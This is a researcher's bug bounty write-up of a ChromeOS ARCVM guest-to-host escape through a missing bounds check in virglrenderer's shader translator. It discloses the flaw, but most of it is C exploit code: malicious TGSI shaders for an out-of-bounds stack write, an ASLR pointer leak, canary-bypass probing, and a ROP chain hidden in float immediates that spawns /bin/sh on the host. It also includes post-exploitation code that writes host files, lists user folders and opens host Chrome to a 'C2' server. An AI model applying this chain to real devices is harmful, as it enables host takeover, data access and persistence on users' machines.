---
icon: google
cover: ../../.gitbook/assets/amw_pc (20).jpg
coverY: 136.55761024182078
coverHeight: 390
---

# I Found a Full ChromeOS VM Escape In Google \&Got $5,000.The Other Half Was Worth $500,000 I Missed !

Let me tell you exactly what happened here.

I found a full guest-to-host VM escape on ChromeOS. Android guest to host-side code execution. Persistent access across VM reboots. Host filesystem read/write. Chrome context interaction via the ARC intent bridge. Five-stage exploitation chain, two proof-of-concept files, everything demonstrated.

Google paid me $5,000.

A Google engineer told me directly: if I had delivered the same chain _starting from the web_ initial access through a renderer bug, then pivoting into this -the reward would have been $500,000.

It didn't happen for two reasons, and both were my fault.

**One:** Attack vector was Local, not Network. To trigger this, you need to already be executing code inside ARCVM inside the Android guest. I never found the web delivery primitive that gets you there. No web entry point means the chain starts at "attacker already has Android app execution," which is a meaningfully restricted threat model. Web-delivered chains get the big numbers. Local-only chains don't.

**Two:** The bug was partially fixed by the time I reported. Google's patch addressed the declaration path the `& 0x3f` mask was already applied there. What I found was the instruction path bypass, the second unpatched code path. So technically the fix was in progress and I caught what remained. That matters for bounty calculation a bug that's partially known and partially fixed is worth less than a fresh zero-day.

Both things together: wrong attack vector + partial fix = $5,000 instead of $500,000. The technical depth is the same either way. Scope and timing is what moves the number

Here's the full story.

### What Are We Attacking

<figure><img src="../../.gitbook/assets/image (686).png" alt=""><figcaption></figcaption></figure>

Before the bug, let's set the stage. ChromeOS is the host OS it runs on the hardware, owns Chrome, owns the filesystem, owns the user session. Android apps on ChromeOS don't run natively on the host. They run inside **ARCVM** Android Runtime Container VM a lightweight virtual machine managed by **crosvm**.

The whole point of ARCVM is isolation. Android code lives in the guest. ChromeOS lives on the host. Code inside the VM should not be able to reach the host. That's the security guarantee this chain breaks.

**crosvm** is the VMM it manages the guest and hosts the GPU rendering backend. The rendering library is **virglrenderer**. When Android apps do GPU work  draw calls, shader programs those get forwarded through the virtio-GPU interface to virglrenderer running on the host, which translates them to real GPU commands.

Here's the critical thing: **shader source arrives from the guest as text, and virglrenderer processes it on the host.** Guest-controlled input, host-side parsing, host-side memory. That combination is what makes shader bugs dangerous.

Shaders are written in **TGSI** Gallium's shader IR. virglrenderer parses TGSI, validates it, and translates it. **Shader Storage Buffer Objects (SSBOs)** are GPU buffers shaders can read and write. Each one has a memory qualifier `COHERENT`, `RESTRICT`, etc. stored in a tracking array on the host: `ssbo_memory_qualifier[64]`.

The SSBO index is guest-controlled. The array has 64 entries. You see where this is going.

### The Bug

<figure><img src="../../.gitbook/assets/image (687).png" alt=""><figcaption></figcaption></figure>

#### Open `vrend_shader.c`. Find `set_memory_qualifier()`.

The function records which memory qualifier applies to each SSBO. Simple job given an index and a qualifier, write it into the array.

There are two separate code paths that do this. The **declaration path** handles `DCL BUFFER[N]` lines  when a shader declares which SSBOs it uses. The **instruction path** handles `STORE BUFFER[N]` and `LOAD BUFFER[N]` lines when a shader actually uses an SSBO in an operation.

**Declaration path has the bounds check:**

```c
/* vrend_shader.c — processing DCL BUFFER[N] declarations */
/* vertex and fragment shader path */
ctx->ssbo_memory_qualifier[reg_index & 0x3f] = qualifier;
```

`& 0x3f` forces `reg_index` into 0–63. Array has 64 entries. Correct.

**Instruction path missing the bounds check:**

```c
/* vrend_shader.c — processing STORE/LOAD BUFFER[N] instructions */
/* compute shader instruction path */
ctx->ssbo_memory_qualifier[reg_index] = qualifier;
```

No mask. `reg_index` is whatever the guest put in the TGSI instruction. If the guest says `STORE BUFFER[22716]`, then `reg_index = 22716`, and the write goes to `ssbo_memory_qualifier[22716]`.

The array ends at index 63. Index 22716 is **22,652 bytes past the end of the array.** That write lands on the host's stack frame inside `vrend_convert_shader()` specifically, on the return address.

The developer clearly knew the limit. The mask exists on the declaration path that's not an accident. The instruction path was missed. One line of missing validation, one missing `& 0x3f`, and the guest can write arbitrary bytes into the host stack.

***

### PoC Walkthrough

<figure><img src="../../.gitbook/assets/image (688).png" alt=""><figcaption></figcaption></figure>

Two files. `poc_full_chain.c` handles the five-stage exploitation chain. `poc_user_persist_probe.c` handles post-exploitation host filesystem enumeration, Chrome context probing, persistence.

#### Opening the GPU Interface

Everything starts here. This is how the Android guest talks to virglrenderer:

```c
static int open_drm(void) {
    int fd = open("/dev/dri/renderD128", O_RDWR);
    if (fd < 0) return -1;
    if (init_virgl_ctx(fd) != 0) { close(fd); return -1; }
    return fd;
}

static int init_virgl_ctx(int fd) {
    struct drm_virtgpu_context_set_param p = { .param = 1, .value = 2 };
    struct drm_virtgpu_context_init ci = {
        .num_params = 1,
        .ctx_set_params = (uint64_t)(uintptr_t)&p
    };
    return ioctl(fd, DRM_IOCTL_VIRTGPU_CONTEXT_INIT, &ci);
}
```

`/dev/dri/renderD128` is the DRM render node. Any app inside ARCVM can open this no special privileges needed. That's your entry point into virglrenderer.

#### Submitting the Malicious Shader

The exploit payload lives in the TGSI string. `ssbo_index` is what becomes `reg_index` on the host:

```c
static int submit_ssbo_shader(int ssbo_index, const char *qualifier,
                               int with_image, int multi_byte) {
    char tgsi[8192];
    int pos = 0;

    /* Build a minimal vertex shader with our malicious STORE instruction */
    pos += snprintf(tgsi + pos, sizeof(tgsi) - pos,
        "VERT\n"
        "DCL IN[0]\n"
        "DCL OUT[0], POSITION\n"
        "DCL OUT[1], GENERIC[0]\n"
        "DCL BUFFER[0]\n"
        "DCL TEMP[0..2]\n"
        "IMM[0] FLT32 { 0.0, 0.0, 0.0, 0.0 }\n"
        "0: MOV OUT[0], IN[0]\n"
        "1: MOV OUT[1], IMM[0]\n"
        "2: MOV TEMP[0], IMM[0]\n"
        "3: MOV TEMP[1], IMM[0]\n");

    /* This is the payload — STORE BUFFER[ssbo_index] with qualifier */
    /* virglrenderer calls set_memory_qualifier(ctx, ssbo_index, qualifier) */
    /* On the INSTRUCTION path: ssbo_memory_qualifier[ssbo_index] = qualifier */
    /* No bounds check. ssbo_index = 22716 → write 22652 bytes past array end */
    pos += snprintf(tgsi + pos, sizeof(tgsi) - pos,
        "%d: STORE BUFFER[%d], TEMP[0], TEMP[1], %s\n",
        4, ssbo_index, qualifier);

    pos += snprintf(tgsi + pos, sizeof(tgsi) - pos, "5: END\n");

    return submit_tgsi_shader(tgsi);
}
```

With `qualifier = "COHERENT"` and `ssbo_index = 22716`: one byte gets written to the host stack at offset 22716 from `ssbo_memory_qualifier[0]`. That byte is 0x01 (the COHERENT qualifier enum value on ChromeOS's patched build an OR with 0x01 rather than direct assignment).

With `qualifier = "RESTRICT"`: the write doesn't happen. That's one of the sanity checks in Phase 2.

#### Crash Detection Fork Isolation

The PoC uses fork isolation for every test. The child submits the shader and may crash. The parent checks if the render server is still alive:

```c
static int test_write(int ssbo_off, const char *qualifier,
                      int with_image, int multi_byte) {
    if (!server_alive()) { wait_server(15); if (!server_alive()) return -1; }

    pid_t pid = fork();
    if (pid == 0) {
        signal(SIGALRM, alarm_handler);
        alarm(30);  /* don't hang forever */
        int r = submit_ssbo_shader(ssbo_off, qualifier, with_image, multi_byte);
        _exit(r);
    }

    int status;
    /* parent waits up to 35 seconds */
    int waited = 0;
    while (waited < 35) {
        pid_t w = waitpid(pid, &status, WNOHANG);
        if (w > 0) break;
        usleep(500000);
        waited++;
    }
    if (waited >= 35) {
        kill(pid, SIGKILL);
        waitpid(pid, &status, 0);
        return server_alive() ? 0 : 1;
    }

    if (WIFEXITED(status)) return WEXITSTATUS(status);
    usleep(500000);
    return server_alive() ? 0 : 1;
}

static int server_alive(void) {
    int fd = open("/dev/dri/renderD128", O_RDWR);
    if (fd < 0) return 0;
    if (init_virgl_ctx(fd) != 0) { close(fd); return 0; }
    struct drm_virtgpu_resource_create rc;
    memset(&rc, 0, sizeof(rc));
    rc.target = 2; rc.format = 67; rc.bind = 2;
    rc.width = 4; rc.height = 4; rc.depth = 1;
    rc.array_size = 1; rc.size = 256; rc.stride = 16;
    int r = ioctl(fd, DRM_IOCTL_VIRTGPU_RESOURCE_CREATE, &rc);
    if (r == 0) close_bo(fd, rc.bo_handle);
    close(fd);
    return (r == 0);
}
```

Fresh fd, fresh context, simple ioctl. If that works → server alive. If not → OOB write killed it. That's the crash oracle.

***

## Five-Stage Exploitation Chain

### Stage 1 - ASLR Bypass: Leaked Host Pointers from Uninitialized VRAM

<figure><img src="../../.gitbook/assets/image (689).png" alt=""><figcaption></figcaption></figure>

ASLR randomizes where virglrenderer and libc load in memory on every boot. Without base addresses, ROP gadget addresses are wrong on every run. Need to leak them first.

The leak: when virglrenderer allocates GPU resources, backing memory isn't always zeroed. If a previous allocation left host-side pointer values in that memory region, they survive into the new allocation. A guest that creates texture resources and maps them back through `DRM_IOCTL_VIRTGPU_MAP` can read this residual data.

```c
/* Phase 1: sweep multisample texture resources looking for residual host pointers */

static const struct {
    uint32_t fmt; uint32_t bpp; const char *name;
} fmts[] = {
    { 2, 4, "B8G8R8X8"  }, { 5, 4, "B8G8R8A8"  }, { 7, 4, "A8R8G8B8"  },
    {10, 2, "B5G6R5"    }, {32, 4, "R8G8B8A8"  }, {33, 4, "R8G8B8X8"  },
    {61,16, "R32G32B32A32F"}, {64, 8, "R16G16B16A16F"},
    {67, 4, "R32F"      }, {68, 8, "R32G32F"   },
    {80, 4, "Z32F"      }, {83, 4, "Z24S8"     },
    {90, 1, "R8"        }, {94, 2, "R16"       },
};
static const uint32_t samples[] = {2, 4, 8, 16};
static const uint32_t sizes[]   = {16, 32, 64, 128, 256};

/* For each format × sample count × size combination: */
struct drm_virtgpu_resource_create rc = {0};
rc.target = 2;              /* GL_TEXTURE_2D_MULTISAMPLE */
rc.format = fmts[fi].fmt;
rc.bind = 10;               /* PIPE_BIND_SAMPLER_VIEW | RENDER_TARGET */
rc.width = w; rc.height = h; rc.depth = 1;
rc.array_size = 1; rc.nr_samples = samples[si];
rc.size = w * h * fmts[fi].bpp * samples[si];
rc.stride = w * fmts[fi].bpp;

ioctl(fd, DRM_IOCTL_VIRTGPU_RESOURCE_CREATE, &rc);

struct drm_virtgpu_map mp = {0};
mp.handle = rc.bo_handle;
ioctl(fd, DRM_IOCTL_VIRTGPU_MAP, &mp);

void *ptr = mmap(NULL, rc.size, PROT_READ, MAP_SHARED, fd, mp.offset);
/* scan ptr for host-side pointer values */
```

Then cluster the leaked pointers by 16MB-aligned region to identify base addresses:

```c
static int scan_pointers(uint64_t *buf, int nqwords,
                          uint64_t *virgl_base, uint64_t *libc_base) {
    uint64_t ptrs[4096];
    int nptrs = 0;

    for (int i = 0; i < nqwords && nptrs < 4096; i++) {
        uint64_t v = buf[i];
        if (!v) continue;
        /* host userspace pointer range heuristics */
        if ((v > 0x7f0000000000ULL && v < 0x800000000000ULL) ||
            (v > 0x500000000000ULL && v < 0x600000000000ULL) ||
            (v > 0x000055000000ULL && v < 0x000058000000ULL))
            ptrs[nptrs++] = v;
    }

    /* cluster by 16MB-aligned region, biggest two clusters = virgl + libc */
    // ... clustering logic ...
    return nptrs;
}
```

280 combinations swept 14 formats × 4 sample counts × 5 sizes. `GL_TEXTURE_2D_MULTISAMPLE` resources specifically are good targets because multisample allocations tend to land in memory previously used by the host's graphics stack.

**On ChromeOS R148:** `init_on_alloc=1` zeroes pages before userspace gets them. No residual pointers. This phase fails on ChromeOS. On stock upstream Linux kernels without page zeroing: 200+ leaked host pointers per run, virgl and libc bases recovered.

The OOB write still works without ASLR bypass you can still corrupt the return address. You just need a different approach to control where it redirects. ASLR leak makes the full ROP chain practical.

### Stage 2 - SSBO OOB Write: Proving the Instruction Path Bypass

<figure><img src="../../.gitbook/assets/image (690).png" alt=""><figcaption></figcaption></figure>

Systematic confirmation. Every test tells us something:

```
Phase 2 results on ChromeOS R148:
  SSBO[0]      in-bounds baseline:        survived  [OK]   ← control confirmed
  SSBO[424]    image_arrays (COHERENT):   survived  [OK]   ← silent write confirmed
  SSBO[10000]  deep struct body:          survived  [OK]   ← 10KB reach confirmed  
  SSBO[20000]  near stack frame:          survived  [OK]   ← 20KB reach confirmed
  SSBO[424]    RESTRICT qualifier:        survived  [OK]   ← RESTRICT = no write
  
  [V] SSBO OOB WRITE CONFIRMED — instruction path bypass works
```

`SSBO[424]` with `COHERENT` survives because it hits the `image_arrays` pointer inside `dump_ctx` a pointer to an image array and since no images are allocated, dereferencing it doesn't immediately crash. The write happened silently. That's the primitive.

`SSBO[424]` with `RESTRICT` survives because `RESTRICT` qualifier isn't the one that triggers the write path. Confirms the write is conditional on qualifier type, not just index.

Byte-granularity, 32KB+ range, no server crash. Write primitive confirmed.

### Stage 3 - Canary Bypass: Writing Byte by Byte Around the Canary

<figure><img src="../../.gitbook/assets/image (691).png" alt=""><figcaption></figcaption></figure>

Normal stack overflows hit the canary before the return address. Canary check on function return kills you before you get control. That's the whole point of stack canaries.

But this isn't a linear overflow. The write is **index-based** pick exactly which SSBO index to target, which maps to exactly which byte in the stack frame. Write to index 22716 (return address byte 0). Skip 22660–22667 (the canary) entirely. Never touch it.

Phase 3 probes them one at a time:

```c
/* Test each canary byte individually */
for (int b = 0; b < 8; b++) {
    int off = CFG_SSBO_OFF_CANARY + b;  /* 22660 + b */
    xlog("      byte %d (SSBO[%d]): ", b, off);
    int r = test_write(off, "COHERENT", 0, 0);
    if (r == 1) { xlog("CRASH\n"); canary_crash++; wait_server(10); }
    else if (r == 0) xlog("survived\n");
}

/* Test each return address byte individually */
for (int b = 0; b < 8; b++) {
    int off = CFG_SSBO_OFF_RETADDR + b;  /* 22716 + b */
    xlog("      byte %d (SSBO[%d]): ", b, off);
    int r = test_write(off, "COHERENT", 0, 0);
    if (r == 1) { xlog("CRASH (retaddr byte modified)\n"); ret_crash++; }
    else if (r == 0) xlog("survived (bit 0 already 1 — OR no-op)\n");
}
```

On ChromeOS, the SSBO write is an OR with 0x01 (not direct assignment). Stack canaries always have bit 0 set by design it's a deliberate feature to break certain exploitation primitives. So OR-ing 0x01 into every canary byte is a no-op. Values unchanged. Canary check passes. Server doesn't crash.

```
Canary (SSBO 22660-22667):
  byte 0 (SSBO[22660]): survived
  byte 1 (SSBO[22661]): survived
  byte 2 (SSBO[22662]): survived
  ... all 8 survived

[V] CANARY BYPASS CONFIRMED — all 8 canary bytes survived OR 0x01
[*] We write to retaddr at SSBO[22716-22723] WITHOUT touching canary
```

Canary intact. Return address reachable.

### Stage 4 - Host-Side Code Execution: IMM Stack Pivot

<figure><img src="../../.gitbook/assets/image (692).png" alt=""><figcaption></figcaption></figure>

Here's where it gets genuinely clever.

The write primitive lets us OR 0x01 into individual return address bytes. That's limited you can't write arbitrary full addresses with OR semantics alone. But there's something else on that stack frame.

`dump_ctx` the main structure used during shader translation contains:

```c
struct dump_ctx {
    // ... many fields ...
    struct immed imm[1024];     /* 20 bytes each = 20,480 bytes total */
    // ... more fields ...
    uint8_t ssbo_memory_qualifier[64];   /* ← the array we write past */
    // ... stack layout continues:
    // stack canary    (offset +22660 from ssbo_memory_qualifier[0])
    // saved RBP       (offset +22708)
    // return address  (offset +22716)
};
```

`imm[1024]` is **20,480 bytes of guest-controlled data sitting on the host's stack.** It gets populated directly from the TGSI shader source  `IMM[N] FLT32 { a, b, c, d }` in the shader puts those four float values into `dump_ctx.imm[N]`.

**The idea:** encode a ROP chain as FLT32 immediate values in the shader. Those values land on the host's stack during shader compilation. Then corrupt saved RBP using the OOB write. When `vrend_convert_shader()` returns, `leave; ret` fires `leave` loads the corrupted RBP as the new RSP (stack pivot into the IMM region), `ret` jumps to the first ROP gadget.

**Encoding gadget addresses as floats:**

IEEE 754 floats are just 32-bit bit patterns. Write the float value whose bits exactly match the low 32 bits of your gadget address. `memcpy` from uint32 to float that's bit-casting, not numeric conversion:

```c
static int float_bits_str(uint32_t bits, char *buf, size_t sz) {
    if (bits == 0) { snprintf(buf, sz, "0.0"); return 1; }
    /* NaN and Inf are problematic — TGSI parsers may reject them */
    uint32_t exp = (bits >> 23) & 0xFF;
    uint32_t mantissa = bits & 0x7FFFFF;
    if (exp == 0xFF) {
        if (mantissa == 0) {
            /* Infinity */
            float f; memcpy(&f, &bits, 4);
            snprintf(buf, sz, "%.9e", (double)f);
            return 0; /* warn caller */
        } else {
            /* NaN — definitely problematic */
            snprintf(buf, sz, "0.0");
            return 0;
        }
    }
    float f;
    memcpy(&f, &bits, 4);   /* bit-cast, not conversion */
    snprintf(buf, sz, "%.9e", (double)f);
    return 1;
}

/* Verify the float text round-trips back to the exact bit pattern */
static int verify_float_roundtrip(uint32_t target) {
    char buf[64];
    if (!float_bits_str(target, buf, sizeof(buf))) return 0;
    double d = strtod(buf, NULL);
    float f = (float)d;
    uint32_t got;
    memcpy(&got, &f, 4);
    return got == target;
}
```

**The alignment problem:**

Each `struct immed` is 20 bytes (type field + 4 × 4-byte values). ROP slots are 8 bytes. They don't align. Every IMM entry creates a fixed pattern of clean and poisoned 8-byte slots:

```
IMM entry layout (20 bytes), read as 8-byte ROP entries:
  E0 = (val0 << 32) | type        ← POISONED: type field always 0
  E1 = (val2 << 32) | val1        ← CLEAN: fully controllable
  E2 = (type_next << 32) | val3   ← POISONED: next entry's type bleeds in
```

Pattern across 5 entries (2 IMM entries = 40 bytes = 5 ROP slots):

```
Entry 0: POISONED    Entry 1: CLEAN    Entry 2: POISONED
Entry 3: CLEAN       Entry 4: CLEAN
```

The chain is built to only land `ret` on clean entries. Poisoned entries get consumed by 2-pop gadgets (e.g., `pop rdi; pop r15; ret` consuming one clean + one poisoned):

```
Final ROP chain in IMM entries (5 IMMs = 25 entries):

IMM[S+0]: type=0, val={0, LO(pop_rbx), HI(pop_rbx), 0}
  E0 = 0            ← rbp junk (from leave; pop rbp)
  E1 = pop_rbx;ret  ← 1st gadget: pops E2 into rbx
  E2 = 0            ← rbx = 0 (poisoned, harmless)

IMM[S+1]: type=0, val={LO(pop_rdi_r15), HI(pop_rdi_r15), LO(binsh), HI(binsh)}
  E3 = pop_rdi;pop_r15;ret  ← 2-pop gadget to skip E5
  E4 = binsh                ← rdi = "/bin/sh"

IMM[S+2]: type=0, val={0, LO(pop_rsi), HI(pop_rsi), 0}
  E5 = 0            ← r15 = 0 (poisoned, consumed by pop r15 above)
  E6 = pop_rsi;ret  ← rsi = NULL (E7 is poisoned = 0)
  E7 = 0            ← rsi = NULL (poisoned, value 0)

IMM[S+3]: type=0, val={LO(pop_rax_rbp), HI(pop_rax_rbp), 59, 0}
  E8 = pop_rax;pop_rbp;ret  ← 2-pop to skip poisoned E10
  E9 = 59                   ← rax = 59 (SYS_execve)

IMM[S+4]: type=0, val={0, LO(syscall), HI(syscall), 0}
  E10 = junk        ← poisoned, consumed by pop rbp above
  E11 = syscall     ← execve("/bin/sh", NULL, NULL) in host GPU process
```

FLT32 `type = 0` naturally provides NULL for `argv` and `envp`. The structure of the IMM array works _for_ us.

The TGSI shader that encodes this:

```c
/* Build the RCE TGSI shader — ROP chain in IMM declarations + SSBO OOB for RBP */
int pos = 0;
int S = CFG_IMM_START; /* starting IMM index for ROP chain */

pos += snprintf(tgsi + pos, tgsi_sz - pos,
    "VERT\nDCL IN[0]\nDCL OUT[0], POSITION\nDCL OUT[1], GENERIC[0]\n"
    "DCL BUFFER[0]\nDCL TEMP[0..2]\n");

/* Padding IMMs */
pos += snprintf(tgsi + pos, tgsi_sz - pos,
    "IMM[0] FLT32 { 0.0, 0.0, 0.0, 0.0 }\n"
    "IMM[1] FLT32 { 0.0, 0.0, 0.0, 0.0 }\n");

/* ROP chain IMMs — gadget addresses encoded as FLT32 bit patterns */
for (int i = 0; i < 4; i++) {
    pos += snprintf(tgsi + pos, tgsi_sz - pos,
        "IMM[%d] FLT32 { %s, %s, %s, %s }\n",
        S + i, v_s[i][0], v_s[i][1], v_s[i][2], v_s[i][3]);
}
pos += snprintf(tgsi + pos, tgsi_sz - pos,
    "IMM[%d] FLT32 { %s, %s, %s, %s }\n",
    S + 4, v4[0], v4[1], v4[2], v4[3]);

/* Standard vertex shader body */
pos += snprintf(tgsi + pos, tgsi_sz - pos,
    "0: MOV OUT[0], IN[0]\n1: MOV OUT[1], IMM[0]\n"
    "2: MOV TEMP[0], IMM[0]\n3: MOV TEMP[1], IMM[0]\n");

/* SSBO OOB writes to corrupt saved RBP — byte by byte */
int inst = 4;
for (int b = 0; b < rbp_bytes_to_write && b < 8; b++) {
    pos += snprintf(tgsi + pos, tgsi_sz - pos,
        "%d: STORE BUFFER[%d], TEMP[0], TEMP[1], COHERENT\n",
        inst++, CFG_SSBO_OFF_RBP + b);  /* CFG_SSBO_OFF_RBP = 22708 */
}
pos += snprintf(tgsi + pos, tgsi_sz - pos, "%d: END\n", inst);
```

That shader goes to virglrenderer. virglrenderer puts the ROP chain on its own stack (via IMM processing), corrupts its own saved RBP (via the OOB write in the STORE instruction), and when `vrend_convert_shader()` returns: stack pivots into `dump_ctx.imm[]`, ROP chain fires, `execve("/bin/sh", NULL, NULL)` runs in the host render process.

That's a shell on the host. From an Android guest. With no developer mode and no user interaction.

### Stage 5 - Persistence and Post-Exploitation

<figure><img src="../../.gitbook/assets/image (693).png" alt=""><figcaption></figcaption></figure>

After host-side execution, `poc_user_persist_probe.c` takes over.

**Write a proof file to the host filesystem via virtiofs:**

```c
/* Write proof to host ~/Downloads — virtiofs exposes it as /storage/emulated/0/Download/ */
time_t now = time(NULL);
char proof[256];
int plen = snprintf(proof, sizeof(proof),
    "PERSISTENCE PROBE\nTimestamp: %sWritten from ARCVM guest\n",
    ctime(&now));

int fd = open("/storage/emulated/0/Download/PERSIST_PROBE.txt",
              O_WRONLY|O_CREAT|O_TRUNC, 0644);
if (fd >= 0) { write(fd, proof, plen); close(fd); }
```

This creates a file on the actual ChromeOS host filesystem. It persists after VM reboots.

**Host filesystem access from the guest side:**

```c
struct { const char *path; const char *desc; } paths[] = {
    {"/storage/emulated/0/Download",  "~/Downloads (virtiofs)"},
    {"/storage/emulated/0/Documents", "~/Documents"},
    {"/storage/emulated/0/DCIM",      "~/DCIM"},
    {"/storage/emulated/0/Pictures",  "~/Pictures"},
    {"/storage/emulated/0/Music",     "~/Music"},
    {"/storage/emulated/0/Movies",    "~/Movies"},
    {"/mnt/chromeos",                 "ChromeOS mounts"},
    {NULL, NULL}
};

for (int i = 0; paths[i].path; i++) {
    struct stat st;
    int exists   = (stat(paths[i].path, &st) == 0);
    int writable = (access(paths[i].path, W_OK) == 0);
    LOG("  %s: %s%s\n", paths[i].desc,
        exists ? "EXISTS" : "missing",
        writable ? " [WRITABLE]" : "");
}
```

Six user directories accessible read/write through the virtiofs mount.

**ARC intent bridge opening Chrome from inside the VM:**

This is the post-exploitation primitive that made the Chrome probing possible. Fire an Android intent from inside the VM → Chrome on the host opens a URL → that URL points to the PoC's local HTTP server inside the ARCVM network interface:

```c
/* Fire intent to open URL in host Chrome */
snprintf(cmd, sizeof(cmd),
    "am start -n org.chromium.arc.intent_helper/.ArcIntentHelperActivity "
    "-a android.intent.action.VIEW -d 'http://%s:%d/' 2>&1",
    ARCVM_IP, C2_PORT);  /* ARCVM_IP = "100.115.92.2", C2_PORT = 8889 */
system(cmd);
```

**The probe page** running in Chrome enumerates: Chrome APIs available, `localStorage` and `IndexedDB` writability, service worker registration, host LAN IP via WebRTC leak, external network access, permission state (camera/mic/notifications), clipboard access, and `file://` reads of host paths.

**Persistence across reboots:**

* Android proxy settings survive VM restarts → intercept network traffic
* APK installation from host-side execution → persistent backdoor in Android guest
* Files written to `~/Downloads` via virtiofs → survive on host after reboot

**What didn't work:**

* Chrome session cookie theft — virtiofs doesn't expose `~/.config/google-chrome/`
* Google account takeover — `AccountManager` rejected UID 2000; Google Mobile Services enforced calling-package certificate verification
* Full GMS API access from guest context

The boundary crossing is real and demonstrated. The defense-in-depth around Google accounts held.

***

### The Security Boundary

```mermaid
flowchart TD
    A["Android App\ninside ARCVM guest"]
    B["virtio-GPU DRM\n/dev/dri/renderD128"]
    C["virglrenderer on host\nvrend_convert_shader()"]
    D["set_memory_qualifier()\nINSTRUCTION PATH\nmissing & 0x3f mask"]
    E["OOB write into dump_ctx\nstack frame on host"]
    F["Saved RBP corrupted\nSSBO[22708] OR 0x01"]
    G["IMM[1024] on host stack\n20,480 bytes of guest ROP chain"]
    H["leave; ret fires\nstack pivot into imm[]"]
    I["execve() in host\nrender process"]
    J["Host filesystem\nChrome interaction\nPersistence"]

    A -->|"TGSI: IMM FLT32 + STORE BUFFER[22708]"| B
    B -->|"DRM_IOCTL_VIRTGPU_EXECBUFFER"| C
    C -->|"processes SSBO instruction"| D
    D -->|"reg_index = 22708 → no bounds check"| E
    E --> F
    C -->|"IMM declarations populate imm[]"| G
    F -->|"vrend_convert_shader() returns"| H
    G --> H
    H -->|"RSP → dump_ctx.imm[S]"| I
    I --> J
```

***

### Impact Summary

| What                                               | Status                                             |
| -------------------------------------------------- | -------------------------------------------------- |
| Guest-to-host VM escape                            | **Demonstrated**                                   |
| Host-side code execution (render process)          | **Demonstrated**                                   |
| Host filesystem access 6 user dirs via virtiofs    | **Demonstrated**                                   |
| Persistent host file writes across reboots         | **Demonstrated**                                   |
| Android network traffic interception               | **Demonstrated** (proxy config)                    |
| Chrome renderer JS execution via ARC intent bridge | **Demonstrated**                                   |
| Google account metadata                            | Partial                                            |
| Chrome session token theft                         | Not demonstrated virtiofs ≠ Chrome profile dir     |
| Full Google account takeover                       | Not demonstrated AccountManager + GMS cert blocked |

Stock consumer device. No setup. Any Android app inside ARCVM can reach the DRM render node and trigger this.

***

## How I Found This

<figure><img src="../../.gitbook/assets/image (694).png" alt=""><figcaption></figcaption></figure>

Started with `vrend_shader.c` and traced how SSBO indices flow from guest shader source through parsing to the qualifier array writes. Compared declaration handling and instruction handling side by side. The mask is obvious on the declaration path. Its absence on the instruction path is obvious once you're looking at both.

Then worked out what's adjacent to `ssbo_memory_qualifier[]` on the stack read the `dump_ctx` structure definition, calculated the offsets, understood what a byte-granularity write at different distances could reach.

<figure><img src="../../.gitbook/assets/image (696).png" alt=""><figcaption></figcaption></figure>

The ASLR leak came from understanding how GPU resource allocation works and sweeping parameter combinations to find which resource types left residual host pointer data readable from the guest.

The IMM stack pivot was the key insight  `dump_ctx.imm[1024]` puts 20,480 bytes of guest-controlled data on the host's stack during shader compilation. That's not a generic technique. It's specific to how virglrenderer's TGSI translator works. TGSI FLT32 declarations as a channel for encoding binary data, combined with the OOB write reaching saved RBP, is what made full RCE viable without a separate write-what-where primitive.

The 20-byte IMM entry / 8-byte ROP slot alignment problem took a while. Working out exactly which slots are clean versus poisoned, designing gadget selection around 2-pop gadgets to consume poisoned entries, verifying float round-trip fidelity for every gadget address the comments in `build_rce_tgsi()` show multiple revisions before the layout was right.

***

### Google's Response and the Bounty&#x20;

<figure><img src="../../.gitbook/assets/image (684).png" alt=""><figcaption></figcaption></figure>
